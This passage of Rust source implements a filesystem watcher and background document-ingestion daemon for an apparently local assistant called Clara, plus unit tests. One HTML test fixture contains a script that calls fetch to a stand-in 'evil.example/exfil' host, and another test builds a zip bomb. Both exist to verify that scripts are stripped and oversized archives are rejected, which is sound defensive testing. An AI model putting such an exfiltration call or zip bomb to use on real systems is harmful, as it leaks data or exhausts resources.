    rx: Option<mpsc::Receiver<Vec<PathBuf>>>,
}

impl LibraryWatcher {
    fn start_with_forwarder<F>(root: &Path, debounce_ms: u64, on_batch: F) -> Result<
        notify_debouncer_mini::Debouncer<notify_debouncer_mini::notify::RecommendedWatcher>,
        LibraryError,
    >
    where
        F: Fn(Vec<PathBuf>) + Send + 'static,
    {
        let mut debouncer = new_debouncer(
            Duration::from_millis(debounce_ms.max(50)),
            move |res: DebounceEventResult| {
                if let Ok(DebouncedEventBatch::Events(events)) = res {
                    let paths: Vec<PathBuf> = events.into_iter().map(|e| e.path).collect();
                    on_batch(paths);
                } else if let Ok(DebouncedEventBatch::Rescan) = res {
                    on_batch(Vec::new());
                }
            },
        )
        .map_err(|e| LibraryError::Io(format!("start watcher: {e}")))?;

        debouncer
            .watcher()
            .watch(root, RecursiveMode::Recursive)
            .map_err(|e| LibraryError::Io(format!("watch {}: {e}", root.display())))?;

        Ok(debouncer)
    }

    pub fn start(root: &Path, debounce_ms: u64) -> Result<Self, LibraryError> {
        let (tx, rx) = mpsc::channel::<Vec<PathBuf>>();
        let debouncer = Self::start_with_forwarder(root, debounce_ms, move |paths| {
            let _ = tx.send(paths);
        })?;

        Ok(Self {
            _debouncer: debouncer,
            rx: Some(rx),
        })
    }

    fn start_tokio_channel(
        root: &Path,
        debounce_ms: u64,
        tx: tokio_mpsc::UnboundedSender<Vec<PathBuf>>,
    ) -> Result<Self, LibraryError> {
        let debouncer = Self::start_with_forwarder(root, debounce_ms, move |paths| {
            let _ = tx.send(paths);
        })?;
        Ok(Self {
            _debouncer: debouncer,
            rx: None,
        })
    }

    /// Drains any pending debounced path batches without blocking.
    pub fn drain_pending(&self) -> Vec<Vec<PathBuf>> {
        let mut batches = Vec::new();
        if let Some(rx) = &self.rx {
            while let Ok(b) = rx.try_recv() {
                batches.push(b);
            }
        }
        batches
    }
}

/// Configuration for the background async [`LibraryDaemon`].
#[derive(Debug, Clone)]
pub struct LibraryDaemonConfig {
    pub root: PathBuf,
    pub settings: LibrarySettings,
    pub chunk_max_chars: usize,
    pub watch_debounce_ms: u64,
    pub per_file_timeout: Duration,
}

impl LibraryDaemonConfig {
    pub fn new(root: PathBuf, settings: LibrarySettings) -> Self {
        Self {
            root,
            settings,
            chunk_max_chars: 1000,
            watch_debounce_ms: 150,
            per_file_timeout: Duration::from_secs(30),
        }
    }
}

/// Runtime telemetry counters exposed by [`LibraryDaemon`].
#[derive(Debug, Clone, Default, Serialize, Deserialize, PartialEq, Eq)]
pub struct LibraryDaemonStats {
    pub reconcile_runs: u64,
    pub watch_batches: u64,
    pub files_processed: u64,
    pub files_ingested: u64,
    pub files_unchanged: u64,
    pub files_failed: u64,
    pub files_timed_out: u64,
    pub missing_marked: u64,
    pub last_error: Option<String>,
}

/// Async Tokio background daemon combining [`LibraryWatcher`], periodic `reconcile_seconds` ticks,
/// bounded `Semaphore(workers)` concurrency, per-file `tokio::time::timeout`, and clean shutdown.
pub struct LibraryDaemon {
    shutdown_tx: watch::Sender<bool>,
    cancellation: CancellationToken,
    reconcile_tx: tokio_mpsc::Sender<()>,
    stats: Arc<Mutex<LibraryDaemonStats>>,
    join_handle: Option<JoinHandle<()>>,
}

impl LibraryDaemon {
    /// Spawns the async background ingestion daemon on the active Tokio runtime.
    pub fn start(
        store: Arc<Mutex<SoulStore>>,
        config: LibraryDaemonConfig,
        cancellation: Option<CancellationToken>,
    ) -> Result<Self, LibraryError> {
        let cancellation = cancellation.unwrap_or_default();
        let (shutdown_tx, mut shutdown_rx) = watch::channel(false);
        let (reconcile_tx, mut reconcile_rx) = tokio_mpsc::channel::<()>(8);
        let (watch_tx, mut watch_rx) = tokio_mpsc::unbounded_channel::<Vec<PathBuf>>();
        let stats = Arc::new(Mutex::new(LibraryDaemonStats::default()));
        let semaphore = Arc::new(Semaphore::new(config.settings.workers.max(1)));

        let initial_watcher = if config.settings.enabled && config.settings.watch && config.root.exists()
        {
            Some(LibraryWatcher::start_tokio_channel(
                &config.root,
                config.watch_debounce_ms,
                watch_tx.clone(),
            )?)
        } else {
            None
        };

        let task_stats = Arc::clone(&stats);
        let task_cancel = cancellation.clone();
        let join_handle = tokio::spawn(async move {
            let mut watcher = initial_watcher;
            let reconcile_secs = config.settings.reconcile_seconds.max(1);
            let mut reconcile_tick = tokio::time::interval(Duration::from_secs(reconcile_secs));
            reconcile_tick.set_missed_tick_behavior(tokio::time::MissedTickBehavior::Skip);

            let mut cancel_poll_tick = tokio::time::interval(Duration::from_millis(50));
            cancel_poll_tick.set_missed_tick_behavior(tokio::time::MissedTickBehavior::Skip);

            loop {
                if *shutdown_rx.borrow() || task_cancel.is_cancelled() {
                    break;
                }

                tokio::select! {
                    biased;
                    changed = shutdown_rx.changed() => {
                        if changed.is_err() || *shutdown_rx.borrow() {
                            break;
                        }
                    }
                    _ = cancel_poll_tick.tick() => {
                        if task_cancel.is_cancelled() {
                            break;
                        }
                    }
                    Some(()) = reconcile_rx.recv() => {
                        Self::maybe_attach_watcher(&config, &watch_tx, &mut watcher, &task_stats);
                        if config.settings.enabled {
                            Self::run_reconcile(
                                &store,
                                &config,
                                &semaphore,
                                &task_stats,
                                &task_cancel,
                            ).await;
                        }
                    }
                    _ = reconcile_tick.tick() => {
                        Self::maybe_attach_watcher(&config, &watch_tx, &mut watcher, &task_stats);
                        if config.settings.enabled {
                            Self::run_reconcile(
                                &store,
                                &config,
                                &semaphore,
                                &task_stats,
                                &task_cancel,
                            ).await;
                        }
                    }
                    Some(paths) = watch_rx.recv() => {
                        if !config.settings.enabled {
                            continue;
                        }
                        if paths.is_empty() {
                            Self::run_reconcile(
                                &store,
                                &config,
                                &semaphore,
                                &task_stats,
                                &task_cancel,
                            ).await;
                        } else {
                            Self::process_watch_batch(
                                &store,
                                &config,
                                &semaphore,
                                paths,
                                &task_stats,
                                &task_cancel,
                            ).await;
                        }
                    }
                }
            }
        });

        Ok(Self {
            shutdown_tx,
            cancellation,
            reconcile_tx,
            stats,
            join_handle: Some(join_handle),
        })
    }

    fn maybe_attach_watcher(
        config: &LibraryDaemonConfig,
        watch_tx: &tokio_mpsc::UnboundedSender<Vec<PathBuf>>,
        watcher: &mut Option<LibraryWatcher>,
        stats: &Arc<Mutex<LibraryDaemonStats>>,
    ) {
        if watcher.is_none()
            && config.settings.enabled
            && config.settings.watch
            && config.root.exists()
        {
            match LibraryWatcher::start_tokio_channel(
                &config.root,
                config.watch_debounce_ms,
                watch_tx.clone(),
            ) {
                Ok(w) => *watcher = Some(w),
                Err(e) => {
                    if let Ok(mut s) = stats.lock() {
                        s.last_error = Some(e.to_string());
                    }
                }
            }
        }
    }

    async fn run_bounded_file_batch(
        store: &Arc<Mutex<SoulStore>>,
        canon_root: &Path,
        paths: Vec<PathBuf>,
        config: &LibraryDaemonConfig,
        semaphore: &Arc<Semaphore>,
        stats: &Arc<Mutex<LibraryDaemonStats>>,
        cancellation: &CancellationToken,
    ) {
        let mut handles = Vec::with_capacity(paths.len());
        for path in paths {
            if cancellation.is_cancelled() {
                break;
            }
            let Ok(permit) = Arc::clone(semaphore).acquire_owned().await else {
                break;
            };
            let store = Arc::clone(store);
            let canon_root = canon_root.to_path_buf();
            let settings = config.settings.clone();
            let chunk_max_chars = config.chunk_max_chars;
            let timeout_dur = config.per_file_timeout;
            let stats = Arc::clone(stats);
            let path_for_err = path.clone();

            handles.push(tokio::spawn(async move {
                let _permit = permit;
                let blocking = tokio::task::spawn_blocking(move || {
                    ingest_single_file_shared(
                        &store,
                        &canon_root,
                        &path,
                        &settings,
                        chunk_max_chars,
                    )
                });
                match tokio::time::timeout(timeout_dur, blocking).await {
                    Ok(Ok(Ok(res))) => {
                        if let Ok(mut s) = stats.lock() {
                            s.files_processed += 1;
                            match res.status {
                                IngestionStatus::Ok => s.files_ingested += 1,
                                IngestionStatus::Unchanged => s.files_unchanged += 1,
                                _ => s.files_failed += 1,
                            }
                        }
                    }
                    Ok(Ok(Err(e))) => {
                        if let Ok(mut s) = stats.lock() {
                            s.files_processed += 1;
                            s.files_failed += 1;
                            s.last_error = Some(e.to_string());
                        }
                    }
                    Ok(Err(join_err)) => {
                        if let Ok(mut s) = stats.lock() {
                            s.files_processed += 1;
                            s.files_failed += 1;
                            s.last_error = Some(format!("worker panicked: {join_err}"));
                        }
                    }
                    Err(_) => {
                        if let Ok(mut s) = stats.lock() {
                            s.files_processed += 1;
                            s.files_failed += 1;
                            s.files_timed_out += 1;
                            s.last_error = Some(format!(
                                "per-file ingestion timed out after {:?}: {}",
                                timeout_dur,
                                path_for_err.display()
                            ));
                        }
                    }
                }
            }));
        }

        for handle in handles {
            let _ = handle.await;
        }
    }

    async fn run_reconcile(
        store: &Arc<Mutex<SoulStore>>,
        config: &LibraryDaemonConfig,
        semaphore: &Arc<Semaphore>,
        stats: &Arc<Mutex<LibraryDaemonStats>>,
        cancellation: &CancellationToken,
    ) {
        if !config.root.exists() {
            if let Ok(mut s) = stats.lock() {
                s.reconcile_runs += 1;
            }
            return;
        }
        let canon_root = match fs::canonicalize(&config.root) {
            Ok(p) => p,
            Err(e) => {
                if let Ok(mut s) = stats.lock() {
                    s.reconcile_runs += 1;
                    s.last_error = Some(format!("canonicalize {}: {e}", config.root.display()));
                }
                return;
            }
        };

        let scan_root = canon_root.clone();
        let files = match tokio::task::spawn_blocking(move || {
            let mut out = Vec::new();
            collect_files_bounded(&scan_root, &scan_root, 0, &mut out)?;
            Ok::<_, LibraryError>(out)
        })
        .await
        {
            Ok(Ok(f)) => f,
            Ok(Err(e)) => {
                if let Ok(mut s) = stats.lock() {
                    s.reconcile_runs += 1;
                    s.last_error = Some(e.to_string());
                }
                return;
            }
            Err(e) => {
                if let Ok(mut s) = stats.lock() {
                    s.reconcile_runs += 1;
                    s.last_error = Some(format!("directory scan panicked: {e}"));
                }
                return;
            }
        };

        let mut seen_paths = HashSet::with_capacity(files.len());
        for p in &files {
            seen_paths.insert(p.to_string_lossy().into_owned());
        }

        Self::run_bounded_file_batch(
            store,
            &canon_root,
            files,
            config,
            semaphore,
            stats,
            cancellation,
        )
        .await;

        let store_clone = Arc::clone(store);
        let root_clone = canon_root;
        let missing_res = tokio::task::spawn_blocking(move || {
            let mut guard = store_clone
                .lock()
                .map_err(|_| LibraryError::Io("SoulStore mutex poisoned".into()))?;
            reconcile_missing_under_root(&mut guard, &root_clone, &seen_paths)
        })
        .await;

        if let Ok(mut s) = stats.lock() {
            s.reconcile_runs += 1;
            match missing_res {
                Ok(Ok(n)) => s.missing_marked += n as u64,
                Ok(Err(e)) => s.last_error = Some(e.to_string()),
                Err(e) => s.last_error = Some(format!("reconcile missing panicked: {e}")),
            }
        }
    }

    async fn process_watch_batch(
        store: &Arc<Mutex<SoulStore>>,
        config: &LibraryDaemonConfig,
        semaphore: &Arc<Semaphore>,
        raw_paths: Vec<PathBuf>,
        stats: &Arc<Mutex<LibraryDaemonStats>>,
        cancellation: &CancellationToken,
    ) {
        if !config.root.exists() {
            return;
        }
        let Ok(canon_root) = fs::canonicalize(&config.root) else {
            return;
        };

        let mut unique = HashSet::new();
        let mut to_ingest = Vec::new();
        let mut maybe_deleted = Vec::new();

        for p in raw_paths {
            if !unique.insert(p.clone()) {
                continue;
            }
            match fs::symlink_metadata(&p) {
                Ok(meta) => {
                    if meta.is_file() || meta.file_type().is_symlink() {
                        to_ingest.push(p);
                    } else if meta.is_dir() {
                        let _ = collect_files_bounded(&canon_root, &p, 0, &mut to_ingest);
                    }
                }
                Err(_) => {
                    maybe_deleted.push(p);
                }
            }
        }

        if !to_ingest.is_empty() {
            Self::run_bounded_file_batch(
                store,
                &canon_root,
                to_ingest,
                config,
                semaphore,
                stats,
                cancellation,
            )
            .await;
        }

        if !maybe_deleted.is_empty() {
            let store_clone = Arc::clone(store);
            let cfg_root = config.root.clone();
            let canon_root_clone = canon_root.clone();
            let missing_res = tokio::task::spawn_blocking(move || {
                let guard = store_clone
                    .lock()
                    .map_err(|_| LibraryError::Io("SoulStore mutex poisoned".into()))?;
                let now = SoulStore::now_secs();
                let mut marked = 0usize;
                for p in maybe_deleted {
                    if fs::symlink_metadata(&p).is_err() {
                        let mut candidates = vec![p.to_string_lossy().into_owned()];
                        if let Ok(rel) = p.strip_prefix(&cfg_root) {
                            candidates.push(canon_root_clone.join(rel).to_string_lossy().into_owned());
                        }
                        for path_str in candidates {
                            let doc_id = compute_doc_id(&path_str);
                            let changed = guard.conn().execute(
                                "UPDATE documents SET available_at_source = 0, warnings = 'missing_at_source', updated_at = ?1 WHERE doc_id = ?2 AND available_at_source = 1",
                                params![now, doc_id],
                            )?;
                            if changed > 0 {
                                guard.conn().execute(
                                    "UPDATE memory_items SET unavailable_at_source = 1 WHERE source_id = ?1",
                                    params![doc_id],
                                )?;
                                marked += changed;
                                break;
                            }
                        }
                    }
                }
                Ok::<_, LibraryError>(marked)
            })
            .await;

            if let Ok(Ok(n)) = missing_res {
                if let Ok(mut s) = stats.lock() {
                    s.missing_marked += n as u64;
                }
            }
        }

        if let Ok(mut s) = stats.lock() {
            s.watch_batches += 1;
        }
    }

    /// Returns a snapshot of current daemon counters.
    pub fn stats(&self) -> LibraryDaemonStats {
        self.stats.lock().map(|s| s.clone()).unwrap_or_default()
    }

    /// Returns a clone of the cooperative cancellation token used by this daemon.
    pub fn cancellation_token(&self) -> CancellationToken {
        self.cancellation.clone()
    }

    /// Requests an immediate out-of-band directory reconciliation.
    pub async fn trigger_reconcile(&self) -> Result<(), LibraryError> {
        self.reconcile_tx
            .send(())
            .await
            .map_err(|_| LibraryError::Io("library daemon already stopped".into()))
    }

    /// Signals the daemon to shut down without awaiting task termination.
    pub fn request_shutdown(&self) {
        self.cancellation.cancel();
        let _ = self.shutdown_tx.send(true);
    }

    /// Signals shutdown and awaits clean background task completion.
    pub async fn shutdown(mut self) {
        self.request_shutdown();
        if let Some(handle) = self.join_handle.take() {
            let _ = handle.await;
        }
    }
}

impl Drop for LibraryDaemon {
    fn drop(&mut self) {
        self.cancellation.cancel();
        let _ = self.shutdown_tx.send(true);
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::io::Write;
    use zip::write::SimpleFileOptions;
    use zip::{CompressionMethod, ZipWriter};

    fn make_temp_dir(tag: &str) -> PathBuf {
        let dir = std::env::temp_dir().join(format!(
            "clara_lib_unit_{tag}_{}_{}",
            std::process::id(),
            SoulStore::now_secs()
        ));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).unwrap();
        dir
    }

    fn build_odt_bytes(content_xml: &str, compression: CompressionMethod) -> Vec<u8> {
        let mut cursor = Cursor::new(Vec::new());
        {
            let mut zw = ZipWriter::new(&mut cursor);
            let opts = SimpleFileOptions::default().compression_method(compression);
            zw.start_file("mimetype", SimpleFileOptions::default().compression_method(CompressionMethod::Stored))
                .unwrap();
            zw.write_all(b"application/vnd.oasis.opendocument.text").unwrap();
            zw.start_file("content.xml", opts).unwrap();
            zw.write_all(content_xml.as_bytes()).unwrap();
            zw.finish().unwrap();
        }
        cursor.into_inner()
    }

    #[test]
    fn capability_matrix_is_honest_about_ocr_and_html_odt() {
        let matrix = format_capability_matrix();
        let ocr = matrix.iter().find(|f| f.format.contains("OCR")).unwrap();
        assert!(!ocr.supported);
        let docx = matrix.iter().find(|f| f.format == "docx").unwrap();
        assert!(docx.supported);
        let html = matrix.iter().find(|f| f.format == "html").unwrap();
        assert!(html.supported);
        assert!(html.extractor.contains("quick-xml"));
        let odt = matrix.iter().find(|f| f.format == "odt").unwrap();
        assert!(odt.supported);
        assert!(odt.extractor.contains("zip") && odt.extractor.contains("quick-xml"));
    }

    #[test]
    fn html_extractor_strips_scripts_decodes_entities_and_extracts_tables() {
        let html = br#"<!DOCTYPE html>
<html>
<head>
  <title>ClaraOS &amp; Dreadnought</title>
  <style>.hidden { display: none; } /* </script> */</style>
  <script type="text/javascript">
    const secret = "SHOULD_NOT_APPEAR";
    if (1 < 2 && 3 > 1) { fetch("https://evil.example/exfil"); }
  </script>
</head>
<body>
  <noscript>NOSCRIPT_SHOULD_NOT_APPEAR</noscript>
  <!-- <p>COMMENT_SHOULD_NOT_APPEAR</p> -->
  <h1>Architecture &mdash; Overview</h1>
  <p>Clara runs with 100&#37; local storage &amp; &#x201C;zero&#x201D; network fetches. R&D rocks&nbsp;!</p>
  <table>
    <tr><th>Component</th><th>Budget</th></tr>
    <tr><td>VRAM</td><td>16 GB &copy;</td></tr>
  </table>
</body>
</html>"#;

        let blocks = extract_html(html, 64 * 1024).expect("HTML extraction should succeed");
        let joined = blocks
            .iter()
            .map(|b| b.text.as_str())
            .collect::<Vec<_>>()
            .join("\n");

        assert!(!joined.contains("SHOULD_NOT_APPEAR"));
        assert!(!joined.contains("NOSCRIPT_SHOULD_NOT_APPEAR"));
        assert!(!joined.contains("COMMENT_SHOULD_NOT_APPEAR"));
        assert!(!joined.contains("display: none"));
        assert!(joined.contains("ClaraOS & Dreadnought"));
        assert!(joined.contains("Architecture \u{2014} Overview"));
        assert!(joined.contains("100% local storage & \u{201C}zero\u{201D} network fetches. R&D rocks !"));
        assert!(joined.contains("Component: VRAM | Budget: 16 GB \u{00A9}"));

        assert!(blocks.iter().any(|b| matches!(
            &b.locator,
            DocumentLocator::HtmlSection { heading: Some(h), element, .. }
            if h.contains("Architecture") && element == "h1"
        )));
        assert!(blocks.iter().any(|b| matches!(
            &b.locator,
            DocumentLocator::HtmlSection { element, .. }
            if element == "table:row_1"
        )));

        // Enforce max_extracted_bytes
        let err = extract_html(html, 20).unwrap_err();
        assert_eq!(err.0, IngestionStatus::Oversized);
    }

    #[test]
    fn odt_extractor_reads_headings_paragraphs_tables_and_rejects_zip_bombs() {
        let content_xml = r#"<?xml version="1.0" encoding="UTF-8"?>
<office:document-content xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0"
  xmlns:text="urn:oasis:names:tc:opendocument:xmlns:text:1.0"
  xmlns:table="urn:oasis:names:tc:opendocument:xmlns:table:1.0">
  <office:body>
    <office:text>
      <text:h text:outline-level="1">Memory Architecture</text:h>
      <text:p>Clara uses <text:span>four</text:span><text:s text:c="1"/>memory layers &amp; SQLite.</text:p>
      <table:table table:name="Specs">
        <table:table-row>
          <table:table-cell><text:p>Layer</text:p></table:table-cell>
          <table:table-cell><text:p>Role</text:p></table:table-cell>
        </table:table-row>
        <table:table-row>
          <table:table-cell><text:p>Current</text:p></table:table-cell>
          <table:table-cell><text:p>Active turn</text:p></table:table-cell>
        </table:table-row>
      </table:table>
    </office:text>
  </office:body>
</office:document-content>"#;

        let odt = build_odt_bytes(content_xml, CompressionMethod::Deflated);
        let blocks = extract_odt(&odt, 64 * 1024).expect("ODT extraction should succeed");
        assert_eq!(blocks.len(), 4);
        assert_eq!(blocks[0].text, "Memory Architecture");
        assert!(matches!(
            &blocks[0].locator,
            DocumentLocator::OdtParagraph { heading: Some(h), paragraph_index: 0, table_cell: None }
            if h == "Memory Architecture"
        ));
        assert_eq!(blocks[1].text, "Clara uses four memory layers & SQLite.");
        assert_eq!(blocks[3].text, "Layer: Current | Role: Active turn");
        assert!(matches!(
            &blocks[3].locator,
            DocumentLocator::OdtParagraph { table_cell: Some(c), .. }
            if c == "row_1"
        ));

        // Zip-bomb / decompression ratio guard (> 100:1 over 32 KiB)
        let padding = " ".repeat(200 * 1024);
        let bomb_xml = format!(
            r#"<?xml version="1.0" encoding="UTF-8"?>
<office:document-content xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0"
  xmlns:text="urn:oasis:names:tc:opendocument:xmlns:text:1.0">
  <office:body><office:text><text:p>{padding}</text:p></office:text></office:body>
</office:document-content>"#
        );
        let bomb_odt = build_odt_bytes(&bomb_xml, CompressionMethod::Deflated);
        let err = extract_odt(&bomb_odt, 64 * 1024 * 1024).unwrap_err();
        assert_eq!(err.0, IngestionStatus::Oversized);
        assert!(err.1.contains("zip-bomb"));

        // Enforce max_extracted_bytes on normal ODT
        let small_err = extract_odt(&odt, 20).unwrap_err();
        assert_eq!(small_err.0, IngestionStatus::Oversized);

        // Missing content.xml rejected as EncryptedOrCorrupt
        let mut cursor = Cursor::new(Vec::new());
        {
            let mut zw = ZipWriter::new(&mut cursor);
            zw.start_file("mimetype", SimpleFileOptions::default()).unwrap();
            zw.write_all(b"application/vnd.oasis.opendocument.text").unwrap();
            zw.finish().unwrap();
        }
        let corrupt_err = extract_odt(&cursor.into_inner(), 64 * 1024).unwrap_err();
        assert_eq!(corrupt_err.0, IngestionStatus::EncryptedOrCorrupt);
    }

    #[tokio::test]
    async fn library_daemon_reconciles_watches_and_shuts_down_cleanly() {
        assert_eq!(
            SupportedFormat::from_extension(Path::new("page.htm")),
            Some(SupportedFormat::Html)
        );
        assert_eq!(
            SupportedFormat::from_extension(Path::new("doc.odt")),
            Some(SupportedFormat::Odt)
        );

        let dir = make_temp_dir("daemon");
        let html_path = dir.join("overview.htm");
        fs::write(
            &html_path,
            "<html><body><h1>Daemon</h1><p>Initial HTML payload.</p></body></html>",
        )
        .unwrap();

        let store = Arc::new(Mutex::new(SoulStore::open_in_memory().unwrap()));
        let mut settings = LibrarySettings::default();
        // Long reconcile interval so ODT ingestion below proves LibraryWatcher event processing!
        settings.reconcile_seconds = 60;
        settings.workers = 2;
        let cfg = LibraryDaemonConfig {
            root: dir.clone(),
            settings,
            chunk_max_chars: 500,
            watch_debounce_ms: 60,
            per_file_timeout: Duration::from_secs(5),
        };

        let cancel = CancellationToken::new();
        let daemon = LibraryDaemon::start(Arc::clone(&store), cfg, Some(cancel.clone())).unwrap();

        // Wait for initial reconcile to ingest overview.htm.
        let mut ingested_initial = false;
        for _ in 0..40 {
            let stats = daemon.stats();
            if stats.reconcile_runs >= 1 && stats.files_ingested >= 1 {
                ingested_initial = true;
                break;
            }
            tokio::time::sleep(Duration::from_millis(50)).await;
        }
        assert!(ingested_initial, "expected initial reconcile to ingest .htm file");

        // Write a new ODT file and verify the watcher fires and ingests it before reconcile_seconds!
        let odt_bytes = build_odt_bytes(
            r#"<?xml version="1.0" encoding="UTF-8"?>
<office:document-content xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0"
  xmlns:text="urn:oasis:names:tc:opendocument:xmlns:text:1.0">
  <office:body><office:text><text:p>Watched ODT content</text:p></office:text></office:body>
</office:document-content>"#,
            CompressionMethod::Deflated,
        );
        let odt_path = dir.join("watched.odt");
        fs::write(&odt_path, odt_bytes).unwrap();

        let mut odt_seen = false;
        for _ in 0..60 {
            {
                let guard = store.lock().unwrap();
                let statuses = list_document_statuses(&guard).unwrap();
                if statuses
                    .iter()
                    .any(|s| s.source_path.ends_with("watched.odt") && s.status == "ok")
                {
                    odt_seen = true;
                    break;
                }
            }
            tokio::time::sleep(Duration::from_millis(50)).await;
        }
        assert!(odt_seen, "expected LibraryDaemon watcher to ingest new ODT file");
        assert!(
            daemon.stats().watch_batches >= 1,
            "expected watch_batches >= 1 from LibraryWatcher"
        );

        // Trigger explicit reconcile after deleting overview.htm to verify missing_at_source marking.
        fs::remove_file(&html_path).unwrap();
        daemon.trigger_reconcile().await.unwrap();

        let mut marked_missing = false;
        for _ in 0..40 {
            {
                let guard = store.lock().unwrap();
                let statuses = list_document_statuses(&guard).unwrap();
                if statuses
                    .iter()
                    .any(|s| s.source_path.ends_with("overview.htm") && !s.available_at_source)
                {
                    marked_missing = true;
                    break;
                }
            }
            tokio::time::sleep(Duration::from_millis(50)).await;
        }
        assert!(marked_missing, "expected deleted .htm file to be marked unavailable_at_source");

        daemon.shutdown().await;
        assert!(cancel.is_cancelled());
        let _ = fs::remove_dir_all(&dir);
    }
}
